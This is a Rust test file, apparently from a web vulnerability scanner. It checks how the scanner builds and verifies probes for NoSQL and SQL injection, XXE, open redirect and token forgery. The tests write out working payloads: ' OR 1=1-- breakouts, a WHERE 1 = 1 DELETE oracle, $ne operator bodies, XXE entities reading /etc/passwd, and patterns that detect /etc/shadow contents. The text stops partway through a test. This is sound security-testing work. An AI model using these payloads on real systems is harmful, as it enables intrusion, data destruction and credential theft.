        // `this.id === '<value>'` keeps its last quote.
        assert_eq!(ask(Some('\''), true), "'||[21]=='21");
        assert_eq!(ask(Some('"'), false), "\"||[21]==\"22");
        let (attempt, _) = filter_code_attempt(&probe, None, 21, true);
        assert!(attempt.target.starts_with("/orders?id=0"), "{attempt:?}");
    }

    #[test]
    fn nosql_cases_place_matching_operators_in_the_body() {
        let canary = Canary::new("abc123".to_owned());
        let cases = nosql_cases(
            &probe(VulnClass::NosqlInjection, "/api/user", Entry::Body(None)),
            &canary,
            1,
        );
        assert_eq!(cases.len(), NOSQL_FIELDS.len());
        let absent = nosql_absent_token(&canary, 1);
        assert_eq!(absent.len(), 24);
        assert!(absent.bytes().all(|b| b.is_ascii_hexdigit()));
        let id = cases.iter().find(|case| case.field == "id").unwrap();
        assert_eq!(
            id.match_all.body.as_deref(),
            Some(format!("{{\"id\":{{\"$ne\":\"{absent}\"}}}}").as_str())
        );
        assert_eq!(
            id.match_none_eq.body.as_deref(),
            Some(format!("{{\"id\":{{\"$eq\":\"{absent}\"}}}}").as_str())
        );
        assert_eq!(
            id.match_none_in.body.as_deref(),
            Some("{\"id\":{\"$in\":[]}}")
        );

        let mut targeted = probe(
            VulnClass::NosqlInjection,
            "/api/auth/signup",
            Entry::Body(Some("email".to_owned())),
        );
        targeted.siblings = vec![
            ("name".to_owned(), "jsspector".to_owned()),
            ("password".to_owned(), "Valid1!x".to_owned()),
        ];
        let absent2 = nosql_absent_token(&canary, 2);
        let targeted = nosql_cases(&targeted, &canary, 2);
        assert_eq!(targeted.len(), 1);
        assert_eq!(targeted[0].field, "email");
        // The generic `name` filler is replaced by this case's per-probe-unique numeric identity (so a
        // write handler's unique-key insert does not collide across the three probes); the constrained
        // `password` filler is kept verbatim. The three probes use distinct identities.
        let identity = &targeted[0].identity;
        assert_eq!(identity.len(), 3);
        assert_eq!(
            targeted[0].match_all.body.as_deref(),
            Some(
                format!(
                    "{{\"email\":{{\"$ne\":\"{absent2}\"}},\"name\":{},\"password\":\"Valid1!x\"}}",
                    identity[0]
                )
                .as_str()
            )
        );
        assert_eq!(
            targeted[0].match_none_eq.body.as_deref(),
            Some(
                format!(
                    "{{\"email\":{{\"$eq\":\"{absent2}\"}},\"name\":{},\"password\":\"Valid1!x\"}}",
                    identity[1]
                )
                .as_str()
            )
        );
        assert_ne!(identity[0], identity[1]);
    }

    #[test]
    fn nosql_cases_apply_operators_to_every_filter_credential() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/user/login",
            Entry::Body(Some("email".to_owned())),
        );
        p.siblings = vec![("password".to_owned(), NOSQL_OPERATOR_PLACEHOLDER.to_owned())];

        let absent = nosql_absent_token(&canary, 4);
        let cases = nosql_cases(&p, &canary, 4);
        let email = cases.iter().find(|case| case.field == "email").unwrap();
        assert_eq!(
            email.match_all.body.as_deref(),
            Some(
                format!(
                    "{{\"email\":{{\"$ne\":\"{absent}\"}},\"password\":{{\"$ne\":\"{absent}\"}}}}"
                )
                .as_str()
            )
        );
        assert_eq!(
            email.match_none_eq.body.as_deref(),
            Some(
                format!(
                    "{{\"email\":{{\"$eq\":\"{absent}\"}},\"password\":{{\"$eq\":\"{absent}\"}}}}"
                )
                .as_str()
            )
        );
        assert_eq!(
            email.match_none_in.body.as_deref(),
            Some("{\"email\":{\"$in\":[]},\"password\":{\"$in\":[]}}")
        );
    }

    #[test]
    fn a_document_filtering_sink_keeps_its_siblings_a_constant_string_across_probes() {
        // For a `findOne({ email, code })`-style sink the sibling `email` is ANDed into the query and
        // must match a planted record, so it has to be the same string on the match-all and both
        // match-none probes — never a per-probe-unique number (which would also crash a handler that
        // calls `email.toLowerCase()`). The injected `code` field still carries the operators.
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/api/user/verifymail",
            Entry::Body(Some("code".to_owned())),
        );
        p.nosql_lookup = true;
        p.siblings = vec![("email".to_owned(), ENVELOPE_PLACEHOLDER.to_owned())];
        let absent = nosql_absent_token(&canary, 3);
        let cases = nosql_cases(&p, &canary, 3);
        let code = cases.iter().find(|case| case.field == "code").unwrap();
        assert_eq!(
            code.match_all.body.as_deref(),
            Some(
                format!(
                    "{{\"code\":{{\"$ne\":\"{absent}\"}},\"email\":\"{ENVELOPE_PLACEHOLDER}\"}}"
                )
                .as_str()
            )
        );
        assert_eq!(
            code.match_none_eq.body.as_deref(),
            Some(
                format!(
                    "{{\"code\":{{\"$eq\":\"{absent}\"}},\"email\":\"{ENVELOPE_PLACEHOLDER}\"}}"
                )
                .as_str()
            )
        );
        // The injected field name is distinct from the sentinel the controls carry.
        assert!(code.match_all.body.as_deref().unwrap().contains("$ne"));
    }

    #[test]
    fn a_registration_lookup_gives_each_probe_a_unique_string_identity() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/api/auth/register",
            Entry::Body(Some("referralCode".to_owned())),
        );
        p.nosql_lookup = true;
        p.nosql_inserts_before_sink = true;
        p.siblings = vec![
            ("username".to_owned(), "jsspector".to_owned()),
            ("role".to_owned(), "jsspector".to_owned()),
        ];

        let cases = nosql_cases(&p, &canary, 7);
        let referral = cases
            .iter()
            .find(|case| case.field == "referralCode")
            .unwrap();
        let all = referral.match_all.body.as_deref().unwrap();
        let none = referral.match_none_eq.body.as_deref().unwrap();
        assert!(all.contains("\"username\":\"jsspector-"), "{all}");
        assert!(none.contains("\"username\":\"jsspector-"), "{none}");
        assert_ne!(all, none);
        assert!(all.contains("\"role\":\"jsspector\""), "{all}");
        assert!(none.contains("\"role\":\"jsspector\""), "{none}");
        assert!(
            referral
                .identity
                .iter()
                .all(|value| value.starts_with("jsspector-"))
        );
    }

    #[test]
    fn resolved_nosql_field_does_not_probe_unrelated_common_names() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/api/v2/users/completeEmailLogin",
            Entry::Body(Some("email".to_owned())),
        );
        // The planner mined this from `body("email").isEmail()`. Earlier versions then tried an
        // unrelated `token[$ne]` body member and could attribute a response difference to the
        // email sink merely because its runtime marker also fired. Once the tainted member is known,
        // only that member may carry the operator.
        p.siblings
            .push(("email".to_owned(), "jss@jsspector.test".to_owned()));
        let absent = nosql_absent_token(&canary, 9);
        let cases = nosql_cases(&p, &canary, 9);
        assert_eq!(cases.len(), 1);
        assert_eq!(cases[0].field, "email");
        assert_eq!(
            cases[0].match_all.body.as_deref(),
            Some(format!("{{\"email\":{{\"$ne\":\"{absent}\"}}}}").as_str())
        );
    }

    #[test]
    fn nosql_body_query_override_keeps_a_valid_scalar_in_the_body() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/unsubscribe/{type}",
            Entry::Body(Some("email".to_owned())),
        );
        p.method = Method::Post;
        p.path_fillers
            .push(("type".to_owned(), "alerts".to_owned()));
        p.body_query_override = Some("jss@jsspector.test".to_owned());

        let cases = nosql_cases(&p, &canary, 4);
        let bypass = &cases[0];
        assert_eq!(bypass.field, "email");
        assert!(bypass.match_all.target.contains("email[$ne]="));
        assert_eq!(
            bypass.match_all.body.as_deref(),
            Some("{\"email\":\"jss@jsspector.test\"}")
        );
        assert_eq!(
            bypass.match_all.headers,
            [("Content-Type".to_owned(), "application/json".to_owned())]
        );
    }

    #[test]
    fn nosql_array_element_wraps_the_operator_for_an_iterated_field() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/api/v2/devices/activities/refresh-caches",
            Entry::Body(Some("device_names".to_owned())),
        );
        // The handler iterates `device_names` and queries each element, so the operator rides inside
        // a one-element array — which also satisfies the `.isArray()` body validator.
        p.array_element = true;
        let absent = nosql_absent_token(&canary, 1);
        let cases = nosql_cases(&p, &canary, 1);
        let primary = cases.iter().find(|c| c.field == "device_names").unwrap();
        assert_eq!(
            primary.match_all.body.as_deref(),
            Some(format!("{{\"device_names\":[{{\"$ne\":\"{absent}\"}}]}}").as_str())
        );
        assert_eq!(
            primary.match_none_eq.body.as_deref(),
            Some(format!("{{\"device_names\":[{{\"$eq\":\"{absent}\"}}]}}").as_str())
        );
        assert_eq!(
            primary.match_none_in.body.as_deref(),
            Some("{\"device_names\":[{\"$in\":[]}]}")
        );
        assert_eq!(
            cases.len(),
            1,
            "resolved fields must not grow unrelated probes"
        );
    }

    #[test]
    fn nosql_reproduced_ignores_a_volatile_response_timestamp() {
        let absent = "18e5b2212ed3fb801c5e4000";
        let all = r#"{"devices_refreshed":1,"errors":0,"refreshed_at":"2026-11-07T07:18:35.161Z"}"#;
        let none_eq =
            r#"{"devices_refreshed":0,"errors":1,"refreshed_at":"2026-11-07T07:18:35.245Z"}"#;
        let none_in =
            r#"{"devices_refreshed":0,"errors":1,"refreshed_at":"2026-11-07T07:18:35.319Z"}"#;
        // The match-none responses differ only by their timestamp; the match-all response differs
        // in a semantic field, so the differential still proves operator interpretation.
        assert!(nosql_reproduced(all, none_eq, none_in, absent));
        // Responses that differ *only* by a timestamp are not a differential.
        assert!(!nosql_reproduced(none_eq, none_eq, none_in, absent));
    }

    #[test]
    fn nosql_cases_place_operators_in_the_query_for_a_query_sourced_sink() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::NosqlInjection,
            "/api/v1/course/getCategoryPageDetail",
            Entry::Query("categoryId".to_owned()),
        );
        p.method = Method::Get;
        p.siblings = vec![
            ("year".to_owned(), "2026".to_owned()),
            (
                "categoryId".to_owned(),
                "scalar-must-not-override".to_owned(),
            ),
            ("month".to_owned(), "1".to_owned()),
        ];
        let cases = nosql_cases(&p, &canary, 1);
        let absent = nosql_absent_token(&canary, 1);
        assert_eq!(cases[0].field, "categoryId");
        assert_eq!(cases[0].match_all.verb, "GET");
        assert!(cases[0].match_all.body.is_none());
        assert_eq!(
            cases[0].match_all.target,
            format!(
                "/api/v1/course/getCategoryPageDetail?categoryId[$ne]={absent}&year=2026&month=1"
            )
        );
        assert_eq!(
            cases[0].match_none_eq.target,
            format!(
                "/api/v1/course/getCategoryPageDetail?categoryId[$eq]={absent}&year=2026&month=1"
            )
        );
        assert_eq!(
            cases[0].match_none_in.target,
            format!(
                "/api/v1/course/getCategoryPageDetail?categoryId[$in][]={absent}&year=2026&month=1"
            )
        );
    }

    #[test]
    fn sql_cases_require_a_database_computed_value_and_plain_control() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::SqlInjection,
            "/api/info/{table}/provider",
            Entry::PathParam("table".to_owned()),
        );
        p.method = Method::Post;
        p.sql = Some(SqlPlan {
            columns: vec![
                SqlColumn {
                    name: "MalID".to_owned(),
                    filter: true,
                },
                SqlColumn {
                    name: "DisplayValue".to_owned(),
                    filter: false,
                },
            ],
            body_fields: vec!["id".to_owned()],
            identifier_field: None,
            delete: None,
        });

        let case = sql_cases(&p, &canary, 7).expect("SQL plan produces a differential");
        assert_eq!(case.computed, "jssqliabc123483385794");
        assert!(!case.positive.target.contains(&case.computed));
        assert!(!case.negative.target.contains(&case.computed));
        assert!(case.positive.target.contains("%7C%7C"));
        assert_eq!(case.positive.body.as_deref(), Some("{\"id\":\"jsssent7\"}"));
        assert_eq!(case.negative.body, case.positive.body);

        assert!("response jssqliabc123483385794".contains(&case.computed));
        assert!(!"control response".contains(&case.computed));
        // A page that shows the value without its signs has not worked anything out.
        let shown = ["%27", "%7C", "%28", "%29", "%2A", "*"]
            .iter()
            .fold(case.positive.target.clone(), |text, sign| {
                text.replace(sign, "")
            });
        assert!(shown.contains("jssqliabc1234827110014"), "{shown}");
        assert!(!shown.contains(&case.computed));
    }

    #[test]
    fn a_page_that_changes_by_chance_is_no_sql_difference() {
        let stays = |page: &mut dyn FnMut(bool) -> &'static str| {
            sql_difference_stays(|truth| Some(page(truth).to_owned()), "none", &[])
        };
        assert!(stays(&mut |truth| if truth { "ann" } else { "none" }));
        assert!(!stays(&mut |_| "none"));
        // One of two texts, as the bits of each number say: none of the 255 others may pass.
        let passed = (0..256_u32)
            .filter(|bits| {
                let mut at = 0;
                stays(&mut |_| {
                    at += 1;
                    if bits >> (at - 1) & 1 == 1 {
                        "ann"
                    } else {
                        "none"
                    }
                })
            })
            .count();
        assert_eq!(passed, 1);
        assert!(!sql_difference_stays(|_| None, "none", &[]));
    }

    #[test]
    fn sql_value_cases_break_out_of_the_quote_with_a_boolean_differential() {
        use super::super::plan::SqlValue;
        let mut p = probe(
            VulnClass::SqlInjection,
            "/rest/user/login",
            Entry::Body(Some("email".to_owned())),
        );
        p.method = Method::Post;
        p.sql_value = Some(SqlValue {
            quote: '\'',
            open_parens: 0,
        });
        let canary = Canary::new("abc123".to_owned());

        let cases = sql_value_cases(&p, &canary);
        assert!(!cases.is_empty(), "a value-position plan yields cases");
        let first = &cases[0];
        // Each leg closes the quote after a non-matching prefix (so the original equality is false) and
        // appends a boolean; the legs are identical but for the boolean's truth value, so only SQL
        // evaluation can separate them. No grouping parens were open, so none are closed.
        assert_eq!(
            first.truthy.body.as_deref(),
            Some("{\"email\":\"jssqlvabc123' OR 1=1-- \"}")
        );
        assert_eq!(
            first.falsy_a.body.as_deref(),
            Some("{\"email\":\"jssqlvabc123' OR 1=2-- \"}")
        );
        assert_eq!(
            first.falsy_b.body.as_deref(),
            Some("{\"email\":\"jssqlvabc123' OR 1=3-- \"}")
        );
        assert_eq!(first.truthy.verb, "POST");
        assert_eq!(first.truthy.target, "/rest/user/login");

        // An open grouping paren (a `LIKE` inside `WHERE ((...))`) is re-balanced by the breakout so the
        // statement stays valid once the comment removes the original closers.
        p.sql_value = Some(SqlValue {
            quote: '\'',
            open_parens: 2,
        });
        let paren = &sql_value_cases(&p, &canary)[0];
        assert_eq!(
            paren.truthy.body.as_deref(),
            Some("{\"email\":\"jssqlvabc123')) OR 1=1-- \"}")
        );

        // A truthy response differing from two agreeing falsy responses reproduces; three identical
        // responses (a parameterized sink) do not.
        assert!(sql_blind_reproduced("token", "denied", "denied", &[]));
        assert!(!sql_blind_reproduced("denied", "denied", "denied", &[]));

        // Without a value-position plan there is nothing to drive.
        p.sql_value = None;
        assert!(sql_value_cases(&p, &canary).is_empty());
    }

    #[test]
    fn sql_value_case_twin_carries_the_same_fields_as_a_form_submission() {
        use super::super::plan::SqlValue;
        let mut p = probe(
            VulnClass::SqlInjection,
            "/login",
            Entry::Body(Some("username".to_owned())),
        );
        p.method = Method::Post;
        p.sql_value = Some(SqlValue {
            quote: '\'',
            open_parens: 0,
        });
        let canary = Canary::new("abc123".to_owned());

        // A body-sourced case converts to a form-urlencoded twin: an app that mounts only
        // `express.urlencoded` (never `express.json`) leaves a JSON body unparsed, so the twin is the
        // only leg whose tainted value reaches the sink.
        let case = &sql_value_cases(&p, &canary)[0];
        let twin = sql_value_case_twin(case).expect("a flat body case has a form twin");
        assert_eq!(
            twin.truthy.body.as_deref(),
            Some("username=jssqlvabc123%27%20OR%201%3D1--%20")
        );
        assert!(
            twin.truthy
                .headers
                .iter()
                .any(|(k, v)| k == "Content-Type" && v == "application/x-www-form-urlencoded")
        );
        // The three legs still differ only in the injected boolean's truth value.
        assert_eq!(
            twin.falsy_a.body.as_deref(),
            Some("username=jssqlvabc123%27%20OR%201%3D2--%20")
        );
        assert_eq!(twin.truthy.verb, "POST");
        assert_eq!(twin.truthy.target, "/login");

        // A query-sourced case has no body, so there is no faithful form twin.
        let mut q = probe(
            VulnClass::SqlInjection,
            "/search",
            Entry::Query("q".to_owned()),
        );
        q.method = Method::Get;
        q.sql_value = Some(SqlValue {
            quote: '\'',
            open_parens: 0,
        });
        let query_case = &sql_value_cases(&q, &canary)[0];
        assert!(sql_value_case_twin(query_case).is_none());
    }

    #[test]
    fn sql_blind_cases_flip_only_on_the_bound_where_match() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::SqlInjection,
            "/api/local/tags/remove",
            Entry::Body(None),
        );
        p.method = Method::Post;
        p.sql = Some(SqlPlan {
            columns: vec![
                SqlColumn {
                    name: "id".to_owned(),
                    filter: true,
                },
                SqlColumn {
                    name: "CustomTag".to_owned(),
                    filter: true,
                },
            ],
            body_fields: vec!["id".to_owned(), "type".to_owned()],
            identifier_field: Some("type".to_owned()),
            delete: None,
        });

        let case = sql_blind_cases(&p, &canary, 1).expect("blind plan produces a differential");
        // Every leg is a sub-select entering the interpolated identifier field, with the bound sentinel
        // in the handler's filter field, so all three reach the sink identically.
        let truthy = case.truthy.body.as_deref().unwrap();
        assert!(truthy.contains("\"type\":\"(select 'jsssent1' as id, 'jsssent1' as CustomTag)\""));
        assert!(truthy.contains("\"id\":\"jsssent1\""));
        // The truthy leg's row matches the bound filter; each falsy leg carries a distinct literal that
        // cannot match it.
        assert!(
            case.falsy_a
                .body
                .as_deref()
                .unwrap()
                .contains(&case.volatile[1])
        );
        assert!(
            case.falsy_b
                .body
                .as_deref()
                .unwrap()
                .contains(&case.volatile[2])
        );
        assert_ne!(case.volatile[1], case.volatile[2]);

        // A record-found branch that flips the response while the two non-matching controls agree is a
        // reproduction; after the per-leg literals are stripped the controls collapse to one text.
        let found = "{\"error\":false,\"message\":\"Deleted successfully\"}";
        let miss_a = format!(
            "{{\"error\":true,\"message\":\"Invalid table: {}\"}}",
            case.volatile[1]
        );
        let miss_b = format!(
            "{{\"error\":true,\"message\":\"Invalid table: {}\"}}",
            case.volatile[2]
        );
        assert!(sql_blind_reproduced(
            found,
            &miss_a,
            &miss_b,
            &case.volatile
        ));
        // A handler that rejects every identifier identically, or never branches on the row, does not
        // reproduce.
        assert!(!sql_blind_reproduced(
            &miss_a,
            &miss_a,
            &miss_b,
            &case.volatile
        ));
        assert!(!sql_blind_reproduced(found, found, &miss_b, &case.volatile));
    }

    #[test]
    fn sql_delete_oracle_breaks_out_of_the_quote_and_keeps_the_placeholder_count() {
        let canary = Canary::new("abc123".to_owned());
        let mut p = probe(
            VulnClass::SqlInjection,
            "/api/items/remove",
            Entry::Body(Some("bucket".to_owned())),
        );
        p.method = Method::Post;
        p.sql = Some(SqlPlan {
            columns: vec![
                SqlColumn {
                    name: "account_key".to_owned(),
                    filter: true,
                },
                SqlColumn {
                    name: "tenant_key".to_owned(),
                    filter: true,
                },
            ],
            body_fields: vec!["account_key".to_owned(), "bucket".to_owned()],
            identifier_field: Some("bucket".to_owned()),
            delete: Some(SqlDelete {
                quote: Some('"'),
                placeholders: 2,
            }),
        });

        let oracle = sql_delete_oracle(&p, &canary, 1).expect("destructive oracle is produced");
        // The benign leg names the bare table; its DELETE runs with the handler's bound filter.
        let benign = oracle.benign.body.as_deref().unwrap();
        assert!(benign.contains(&format!("\"bucket\":\"{}\"", oracle.table)));
        // The breakout closes the identifier quote, forces the filter true, supplies exactly as many
        // `?` as the statement binds, then comments the original tail.
        let breakout = oracle.breakout.body.as_deref().unwrap();
        assert!(breakout.contains(&format!(
            "{}\\\" WHERE 1 = 1 OR ? IS NULL OR ? IS NULL --",
            oracle.table
        )));
        // The schema comes from the statement rather than a repository-specific pair of columns, and
        // its planted values differ from the request sentinel, so the benign filter cannot match.
        assert_eq!(oracle.columns, ["account_key", "tenant_key"]);
        assert_ne!(oracle.planted_value, "jsssent1");
        assert_ne!(oracle.table, oracle.sibling);
    }

    #[test]
    fn nosql_reproduction_needs_agreeing_controls_and_a_distinct_match_all() {
        assert!(nosql_reproduced(
            "{\"_id\":\"abc\"}",
            "{\"error\":\"not found\"}",
            "{\"error\":\"not found\"}",
            ""
        ));
        assert!(!nosql_reproduced("not found", "not found", "not found", ""));
        assert!(!nosql_reproduced("record", "echo $eq", "echo $in", ""));
        assert!(!nosql_reproduced("  ", "not found", "not found", ""));
    }

    #[test]
    fn nosql_reproduction_normalizes_operator_echoes_without_accepting_plain_echoes() {
        let token = "jssnomatchtok1";
        let found = "{\"message\":\"already exists\"}";
        let eq = "{\"error\":\"cast { '$eq': 'jssnomatchtok1' }\"}";
        let inside = "{\"error\":\"cast { '$in': [] }\"}";
        assert!(nosql_reproduced(found, eq, inside, token));

        let ne_echo = "{\"echo\":{\"$ne\":\"jssnomatchtok1\"}}";
        let eq_echo = "{\"echo\":{\"$eq\":\"jssnomatchtok1\"}}";
        let in_echo = "{\"echo\":{\"$in\":[]}}";
        assert!(!nosql_reproduced(ne_echo, eq_echo, in_echo, token));
    }

    #[test]
    fn reproduced_reads_the_signal() {
        let canary = Canary::new("TOKEN".to_owned());
        let in_response = Attempt {
            verb: "GET",
            target: "/x".to_owned(),
            body: None,
            headers: Vec::new(),
            signal: Signal::InResponse,
        };
        assert!(reproduced(
            &in_response,
            &canary,
            "...TOKEN...",
            false,
            false
        ));
        assert!(!reproduced(&in_response, &canary, "nothing", true, true));
        assert!(reproduced(
            &in_response,
            &canary,
            r#"{"0":"T","1":"O","2":"K","3":"E","4":"N"}"#,
            false,
            false
        ));
        assert!(reproduced(
            &in_response,
            &canary,
            r#"{"type":"Buffer","data":[84,79,75,69,78]}"#,
            false,
            false
        ));
        assert!(!reproduced(
            &in_response,
            &canary,
            r#"{"0":"N","1":"O","2":"P","3":"E"}"#,
            false,
            false
        ));
        let passwd = Attempt {
            signal: Signal::ResponseContains("root:x:0:0:root:".to_owned()),
            ..in_response.clone()
        };
        assert!(reproduced(
            &passwd,
            &canary,
            "root:x:0:0:root:/root:/bin/bash",
            false,
            false
        ));
        assert!(!reproduced(
            &passwd,
            &canary,
            "/../../../etc/passwd",
            false,
            false
        ));
        let encoded_file = Attempt {
            signal: Signal::Base64FileRead {
                path: "/etc/shadow".to_owned(),
                encoded_prefix: "cm9vdDo".to_owned(),
                decoded_prefix: "root:".to_owned(),
            },
            ..in_response.clone()
        };
        assert!(reproduced(
            &encoded_file,
            &canary,
            "<p>cm9vdDoqOjIwMDAwOjA6OTk5OTk6Nzo6Og==</p>",
            false,
            false
        ));
        assert!(reproduced(
            &encoded_file,
            &canary,
            "root:*:20000:0:99999:7:::",
            false,
            false
        ));
        assert!(!reproduced(&encoded_file, &canary, "nothing", false, false));
        // A page whose stylesheet says `:root:` is not the shadow file, read or decoded.
        let styled = r#"<style>:root:not([data-theme="light"]){--ink:#e9e9e9}</style>"#;
        assert!(!reproduced(&encoded_file, &canary, styled, false, false));
        let shadow = Attempt {
            signal: Signal::ResponseContains(SHADOW_ROOT_PREFIX.to_owned()),
            ..in_response.clone()
        };
        assert!(!reproduced(&shadow, &canary, styled, false, false));
        assert!(reproduced(
            &shadow,
            &canary,
            "root:*:20000:0:99999:7:::\nbin:*:20000:0:99999:7:::",
            false,
            false
        ));
        let encoded_passwd = Attempt {
            signal: Signal::Base64FileRead {
                path: "/etc/passwd".to_owned(),
                encoded_prefix: "cm9vdDo".to_owned(),
                decoded_prefix: "root:".to_owned(),
            },
            ..in_response.clone()
        };
        assert!(reproduced(
            &encoded_passwd,
            &canary,
            "root:x:0:0:root:/root:/bin/bash",
            false,
            false
        ));
        assert!(!reproduced(&encoded_passwd, &canary, styled, false, false));
        let computed = Attempt {
            signal: Signal::ComputedResponse {
                expected: "7654321".to_owned(),
                kind: ComputedResponseKind::ShellArithmetic,
            },
            ..in_response.clone()
        };
        assert!(reproduced(
            &computed,
            &canary,
            "result=7654321",
            false,
            false
        ));
        assert!(!reproduced(
            &computed,
            &canary,
            "expression=123*456",
            false,
            false
        ));
        let written = Attempt {
            signal: Signal::FileWritten(canary.written_file(0)),
            ..in_response.clone()
        };
        assert!(reproduced(&written, &canary, "", true, false));
        assert!(!reproduced(&written, &canary, "", false, false));
        let service = Attempt {
            signal: Signal::ServiceReached(canary.service_token(0)),
            ..in_response
        };
        assert!(reproduced(&service, &canary, "", false, true));
    }

    fn content_type(attempt: &Attempt) -> Option<&str> {
        attempt
            .headers
            .iter()
            .find(|(name, _)| name.eq_ignore_ascii_case("Content-Type"))
            .map(|(_, value)| value.as_str())
    }

    #[test]
    fn a_forged_token_is_signed_like_any_hs256_token() {
        // RFC 4231, test case 1.
        let mac = hmac_sha256(&[0x0b; 20], b"Hi There");
        let hex: String = mac.iter().map(|b| format!("{b:02x}")).collect();
        assert_eq!(
            hex,
            "b0344c61d8db38535ca8afceaf0bf12b881dc200c9833da726e9376c2e32cff7"
        );
        let token = forge_token(&serde_json::json!({ "sub": "1" }), Some("s3cret"));
        let parts: Vec<&str> = token.split('.').collect();
        assert_eq!(parts.len(), 3);
        assert!(
            parts
                .iter()
                .all(|p| !p.contains('=') && !p.contains('+') && !p.contains('/'))
        );
        let unsigned = forge_token(&serde_json::json!({ "sub": "1" }), None);
        assert!(unsigned.ends_with('.'));
        assert_eq!(unsigned.split('.').count(), 3);
    }

    #[test]
    fn a_redirect_target_resolves_to_the_host_a_browser_visits() {
        for (location, host) in [
            ("//evil.example/x", Some("evil.example")),
            ("/\\evil.example", Some("evil.example")),
            ("\\\\evil.example/", Some("evil.example")),
            ("https://evil.example:8443/a?b", Some("evil.example")),
            ("https:/\\evil.example", Some("evil.example")),
            ("HTTPS://user:pass@Evil.Example./", Some("evil.example")),
            ("  //evil.example", Some("evil.example")),
            ("/\t/evil.example", Some("evil.example")),
            ("https://[::1]:3000/", Some("::1")),
            ("/login?next=//evil.example", None),
            ("/jsspector", None),
            ("dashboard", None),
            ("http:relative", None),
            ("javascript:alert(1)", None),
            ("mailto:a@b.example", None),
        ] {
            assert_eq!(
                redirect_host(location).as_deref(),
                host,
                "Location: {location:?}"
            );
        }
        assert!(redirects_to(
            "HTTP/1.1 302\nLocation: //tok.jss-foreign.invalid/\n",
            "tok.jss-foreign.invalid"
        ));
        assert!(!redirects_to(
            "HTTP/1.1 302\nLocation: /tok.jss-foreign.invalid/\n",
            "tok.jss-foreign.invalid"
        ));
        assert!(!redirects_to(
            "Content-Location: //tok.jss-foreign.invalid/\n",
            "tok.jss-foreign.invalid"
        ));
    }

    #[test]
    fn an_open_redirect_is_tried_with_a_per_run_host_in_every_spelling_that_leaves_the_app() {
        let canary = Canary::new("ABC123".to_owned());
        let p = probe(
            VulnClass::OpenRedirect,
            "/login/done",
            Entry::Query("next".to_owned()),
        );
        let attempts = attempts(&p, &canary, 1);
        let host = "abc123.jss-foreign.invalid";
        assert!(!attempts.is_empty());
        assert!(
            attempts
                .iter()
                .all(|a| a.signal == Signal::RedirectsTo(host.to_owned()))
        );
        let values: Vec<String> = attempts
            .iter()
            .filter_map(|a| a.target.split_once("next=").map(|(_, v)| v.to_owned()))
            .collect();
        for spelling in ["%2F%2Fabc123", "%2F%5Cabc123", "https%3A%2F%2Fabc123"] {
            assert!(
                values.iter().any(|v| v.starts_with(spelling)),
                "{spelling} in {values:?}"
            );
        }
        assert_eq!(benign(&p).target, "/login/done?next=%2Fjsspector");
        // A repair is also tried with a tab after the first `/`, which a browser drops.
        let verified = attempts
            .iter()
            .find(|a| a.target.contains("next=%2F%2F"))
            .unwrap();
        let siblings = sibling_attempts(&p, verified, &canary);
        assert!(
            siblings
                .iter()
                .any(|a| a.target.contains("next=%2F%09%2Fabc123")),
            "{siblings:?}"
        );
    }

    #[test]
    fn an_xxe_document_reads_a_file_through_an_external_entity() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::Xxe, "/import", Entry::Body(None));
        p.method = Method::Post;
        let attempts = attempts(&p, &canary, 1);
        // `/etc/passwd`, the planted canary and the marker URL, each under every XML content type.
        assert_eq!(attempts.len(), 3 * XML_BODY_TYPES.len());
        let first = &attempts[0];
        assert_eq!(first.verb, "POST");
        assert_eq!(first.target, "/import");
        let body = first.body.as_deref().unwrap();
        assert!(
            body.starts_with("<?xml"),
            "raw XML, never a JSON string: {body}"
        );
        assert!(body.contains("<!ENTITY jss SYSTEM \"file:///etc/passwd\">"));
        assert!(body.contains("<jss>&jss;</jss>"));
        assert_eq!(
            first.signal,
            Signal::ResponseContains("root:x:0:0:root:".to_owned())
        );
        let types: Vec<_> = attempts[..XML_BODY_TYPES.len()]
            .iter()
            .map(|a| content_type(a).unwrap())
            .collect();
        assert_eq!(types, XML_BODY_TYPES);
        // The canary read is proved by the secret token, the blind form by the marker service.
        let canary_read = &attempts[XML_BODY_TYPES.len()];
        assert!(
            canary_read
                .body
                .as_deref()
                .unwrap()
                .contains(&format!("file://{}", canary.planted_file()))
        );
        assert_eq!(canary_read.signal, Signal::InResponse);
        let blind = attempts.last().unwrap();
        assert!(
            blind
                .body
                .as_deref()
                .unwrap()
                .contains(&canary.service_url(1))
        );
        assert_eq!(
            blind.signal,
            Signal::ServiceReached(canary.service_token(1))
        );
    }

    #[test]
    fn an_xxe_document_in_a_field_or_query_rides_there_encoded() {
        let canary = Canary::new("tok".to_owned());
        let mut field = probe(VulnClass::Xxe, "/feed", Entry::Body(Some("xml".to_owned())));
        field.method = Method::Post;
        let attempt = &attempts(&field, &canary, 1)[0];
        assert_eq!(content_type(attempt), Some("application/json"));
        let body: serde_json::Value =
            serde_json::from_str(attempt.body.as_deref().unwrap()).unwrap();
        assert!(body["xml"].as_str().unwrap().contains("file:///etc/passwd"));

        let query = probe(VulnClass::Xxe, "/render", Entry::Query("doc".to_owned()));
        let attempt = &attempts(&query, &canary, 1)[0];
        assert!(attempt.target.starts_with("/render?doc="));
        assert!(attempt.body.is_none());
    }

    #[test]
    fn xxe_controls_send_a_document_without_a_dtd_in_the_same_shape() {
        let mut p = probe(VulnClass::Xxe, "/import", Entry::Body(None));
        p.method = Method::Post;
        for control in [benign(&p), response_control(&p)] {
            assert_eq!(control.body.as_deref(), Some(XXE_BENIGN_DOCUMENT));
            assert_eq!(content_type(&control), Some("application/xml"));
        }
        assert!(!XXE_BENIGN_DOCUMENT.contains("<!"));
        // The twin of the request that verified keeps its route and exact content type.
        let canary = Canary::new("tok".to_owned());
        let verified = attempts(&p, &canary, 1)
